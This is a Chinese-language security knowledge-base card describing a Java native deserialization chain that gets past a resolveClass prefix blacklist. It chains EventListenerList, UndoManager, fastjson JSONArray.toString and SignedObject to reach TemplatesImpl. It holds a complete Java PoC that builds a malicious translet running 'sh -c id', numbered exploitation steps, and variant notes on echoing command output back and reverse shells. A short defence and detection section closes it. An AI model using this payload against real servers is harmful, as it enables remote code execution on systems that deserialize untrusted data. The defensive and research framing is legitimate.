---
id: web-java-deser-eventlistenerlist-jsonarray-signedobject-templatesimpl
title: TemplatesImpl/BAVE/Jackson 全被 resolveClass 黑名单封禁时：EventListenerList+UndoManager 触发 JSONArray.toString，经 SignedObject 二次反序列化偷渡 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization/jdk
technique: eventlistenerlist-jsonarray-signedobject-second-order
tags:
- java
- deserialization
- native
- fastjson
- templatesimpl
- signedobject
- eventlistenerlist
- undomanager
- hotswappabletargetsource
- xstring
- blacklist-bypass
- jdk
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1070
  verified_at: '2026-12-11T18:01:50+08:00'
  notes: 已对照原文及12张图核对；黑名单三前缀(img01)、完整EXP与链路(EventListenerList→UndoManager→Vector→JSONArray→SignedObject.getObject→内层HSTS/XString→TemplatesImpl)与原文一致；dedup_review复核成立：同目录Jackson短链卡依赖POJONode(Jackson前缀被封)、fastjson BAVE桥卡依赖BAVE(management被封)，本卡外层EventListenerList+fastjson JSONArray桥+内层HSTS/XString为不同环境下的新组合，--force append_scenario合理。原文无实际命中截图，confidence medium恰当
url: /docs/web/java/deserialization/jdk/web-java-deser-eventlistenerlist-jsonarray-signedobject-templatesimpl/
draft: false
kb_aliases:
- EventListenerList SignedObject 二次反序列化
- UndoManager 触发 SignedObject.getObject
- fastjson 原生链绕 resolveClass 前缀黑名单
- TemplatesImpl BAVE Jackson 全封绕过
- SignedObject 偷渡 TemplatesImpl
---

## 一句话结论

当原生反序列化入口在 `resolveClass` 里用类名前缀黑名单同时封掉 `com.sun.org.apache.xalan.internal.xsltc.trax`（TemplatesImpl）、`javax.management`（BadAttributeValueExpException）和 `com.fasterxml.jackson` 时，常见的 fastjson/Jackson 原生链入口全部失效；此时可用 JDK 自带的 `EventListenerList+UndoManager` 作外层 toString 触发点，让外层流中的 fastjson `JSONArray.toString` 调起 `SignedObject.getObject()`——SignedObject 内层新建的普通 `ObjectInputStream` 再次反序列化含 TemplatesImpl 的 HashMap，内层不经过目标黑名单的 `resolveClass`，随后 `XString.equals → JSONArray.toString → getOutputProperties` 链加载字节码执行代码。

## 原理

- **黑名单形态**：入口自定义 `ObjectInputStream` 并重写 `resolveClass(ObjectStreamClass)`，对 `desc.getName()` 做 `startsWith` 前缀匹配，命中 `com.sun.org.apache.xalan.internal.xsltc.trax`、`javax.management`、`com.fasterxml.jackson` 即抛异常。三个前缀分别封死 TemplatesImpl、BAVE 触发点和 Jackson POJONode 触发点。
- **为什么 TC_REFERENCE 引用技巧不行**：引用复用只能让后续出现不再触发 `resolveClass`，但 TemplatesImpl 等被封类必须有第一次出现并被解析的位置；该入口对所有类描述符统一走黑名单，无法让被封前缀在首层过关，因此只能改用"内层流不经过这个 ObjectInputStream"的路线。
- **SignedObject 是嵌套流跳板**：`SignedObject` 构造时把任意 Serializable 对象序列化进 `content` 字段；`getObject()` 内部 `new ObjectInputStream(new ByteArrayInputStream(this.content)).readObject()`，这个新建的流不是目标的 `MyObjectInputStream`，不继承其 `resolveClass` 黑名单（也不继承 JEP290 实例过滤器）。于是内层可以放完整含 TemplatesImpl 的原生 gadget。
- **如何调起 getObject**：fastjson `JSONArray.toString()` 走 `JSON.toJSONString`，会反射调用元素的 getter；`SignedObject.getObject()` 被当作 `object` 属性的 getter 调用，触发二次反序列化。
- **外层 toString 触发点**：`EventListenerList` 的 `readObject` 遍历 `listenerList` 数组并 `add`，把 `UndoManager` 放进监听器数组后进入 `UndoManager.toString()` → `CompoundEdit.toString()` → `Vector.toString()` → `StringBuilder.append`/`String.valueOf` → 元素 `JSONArray.toString()`。整条触发链只用到 JDK 类，不在三个黑名单前缀内。
- **内层 equals→toString 链**：`hashMap` 以两个 `HotSwappableTargetSource`（其 `hashCode` 返回常量、`equals` 委派给 `target.equals`）为 key；把其中一个实例的 `target` 反射改为 `XString("xxx")` 后，HashMap 反序列化重建时的 key 相等比较进入 `XString.equals(JSONArray)`，XString 对非 XString 参数调用其 `toString()`，即 `JSONArray.toString` → 反射 `TemplatesImpl.getOutputProperties()` → `newTransformer()` → `defineTransletClasses` 加载 `_bytecodes` 执行任意字节码。
- **顺序要点**：外层流里依次出现 EventListenerList/UndoManager/Vector/JSONArray/SignedObject，均不被三个前缀拦截；真正的 TemplatesImpl 只存在于 SignedObject.content 的嵌套字节流中。

## 触发条件

- 存在 Java 原生反序列化入口，且入口 `ObjectInputStream` 以类名前缀黑名单封禁 xalan trax / javax.management / jackson；
- classpath 含 fastjson（`JSONArray` 及其 tokenizer/统一 toString 机制）与 spring-aop（`HotSwappableTargetSource`）；
- 目标 JDK 提供 `com.sun.org.apache.xpath.internal.objects.XString` 与 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`（JDK8 最直接，文章以 major version 50 兼容低版本 JDK）；
- 反序列化流未经 JEP415 合并式全局 filter 拦截 `java.security.SignedObject` / `javax.swing.*`。

## 利用步骤

1. 用 Javassist 生成继承 `AbstractTranslet` 的恶意 translet（构造器中执行命令），设置 class 文件 major version 50。
2. 构造 `TemplatesImpl`，反射写入 `_bytecodes`、`_name`、`_tfactory=null`。
3. 内层 gadget：`JSONArray` 装入 templates；两个 `HotSwappableTargetSource` 分别作为 HashMap 的 key/value；反射把其中一个的 `target` 改为 `XString("xxx")`；再以 `{templates: hashMap}` 组 `hashMap1`。
4. 用 DSA 密钥对构造 `SignedObject(hashMap1, privateKey, signature)`——构造器把 hashMap1 自动序列化进 content。
5. 外层：`JSONArray1.add(signedObject)`；把 JSONArray1 加入 `UndoManager` 的 `edits` Vector；`EventListenerList.listenerList = {InternalError.class, undoManager}`；`hashMap2.put(vector, eventListenerList)`。
6. 序列化 hashMap2（可 base64）发送到入口，反序列化时依次触发外层 toString → SignedObject.getObject → 内层 HashMap → XString.equals → TemplatesImpl → 命令执行。

## PoC

```java
// 1) translet 字节码（构造器执行命令）
CtClass c = ClassPool.getDefault().makeClass("A");
c.setSuperclass(ClassPool.getDefault().get(
        "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
c.addConstructor(CtNewConstructor.make(
        "public A() throws Exception { Runtime.getRuntime().exec(new String[]{\"sh\",\"-c\",\"id\"}); }", c));
c.getClassFile().setMajorVersion(50);
byte[] bytecode = c.toBytecode();

// 2) TemplatesImpl
TemplatesImpl t = TemplatesImpl.class.newInstance();
setField(t, "_bytecodes", new byte[][]{bytecode});
setField(t, "_name", "1");
setField(t, "_tfactory", null);

// 3) 内层 HSTS + XString 触发链
JSONArray ja = new JSONArray();
ja.add(t);
HotSwappableTargetSource h1 = new HotSwappableTargetSource(ja);
HotSwappableTargetSource h2 = new HotSwappableTargetSource(new Object());
HashMap<Object, Object> inner = new HashMap<>();
inner.put(h1, h1);
inner.put(h2, h2);
setField(h2, "target", new XString("xxx"));   // 让 equals 走 XString.equals(JSONArray)
HashMap<Object, Object> map1 = new HashMap<>();
map1.put(t, inner);

// 4) SignedObject 二次反序列化载体
KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
kpg.initialize(1024);
PrivateKey pk = kpg.genKeyPair().getPrivate();
SignedObject so = new SignedObject(map1, pk, Signature.getInstance("DSA"));

// 5) 外层 EventListenerList + UndoManager 触发
JSONArray ja1 = new JSONArray();
ja1.add(so);
UndoManager um = new UndoManager();
Vector edits = (Vector) getFieldValue(um, "edits");
edits.add(ja1);
EventListenerList ell = new EventListenerList();
setField(ell, "listenerList", new Object[]{InternalError.class, um});
HashMap<Object, Object> outer = new HashMap<>();
outer.put(edits, ell);

// 6) 序列化 outer 即为最终 payload（setField/getFieldValue 为常规反射工具）
```

变体回显方式：translet 构造器可通过 `RequestContextHolder` 取当前请求/响应，执行请求头中的命令并把输出写回响应（文章在 Spring Boot 环境中的做法），也可直接反弹 shell。

## 变体与关联

- 触发点原子卡：[[web-java-deserialization-jdk-eventlistenerlist-tostring]]（EventListenerList→UndoManager→toString，本链直接复用）。
- 嵌套流绕过原子卡：[[web-java-deserialization-jdk-signedobject-nested-stream-filter-bypass]]（SignedObject.getObject 内层无过滤器）。
- 内层 fastjson 链：[[web-java-deser-fastjson-xstring-hotswappable-tostring-waf-bypass]]（XString.equals→JSONArray→TemplatesImpl 及引用包裹技巧）。
- 同类组合：[[web-java-deserialization-jackson-signedobject-getobject-short-chain]]（Jackson POJONode 触发 SignedObject）、[[web-java-deser-hsts-xstring-pojonode-signedobject-inner-bave-templatesimpl]]（SignedObject 内层 BAVE）。
- 变体：外层触发点可换 BAVE/Jackson（未被封时）；内层可换 BAVE 包裹 TemplatesImpl；SignedObject 也可换成目标 classpath 上其它 readObject 内部新建 ObjectInputStream 的类。
- 与"引用包裹（TC_REFERENCE）"路线互补：后者依赖被封类首现可解析，本路线彻底绕开外层 resolveClass。

## 检测与防御

- 不要用 `resolveClass` 前缀黑名单作安全边界，改用类白名单；禁止对不可信数据使用原生序列化（JSON/Protobuf 替代）。
- JEP290 需配置 JVM 全局 `jdk.serialFilter` 或 JEP415 ObjectInputFilter 工厂，明确拒绝 `java.security.SignedObject`、`javax.swing.event.EventListenerList`、`javax.swing.undo.UndoManager` 等嵌套/触发类；仅 `setObjectInputFilter` 不传播到嵌套流。
- 审计 classpath：服务端不应出现 fastjson 统一 toString、spring-aop、xalan 内部类同时可用且反序列化入口开放的局面；高危 JDK 版本升级。
- 检测序列化流/日志中的 `java.security.SignedObject`、`javax.swing.event.EventListenerList`、`com.sun.org.apache.xpath`、`HotSwappableTargetSource` 等特征类名。
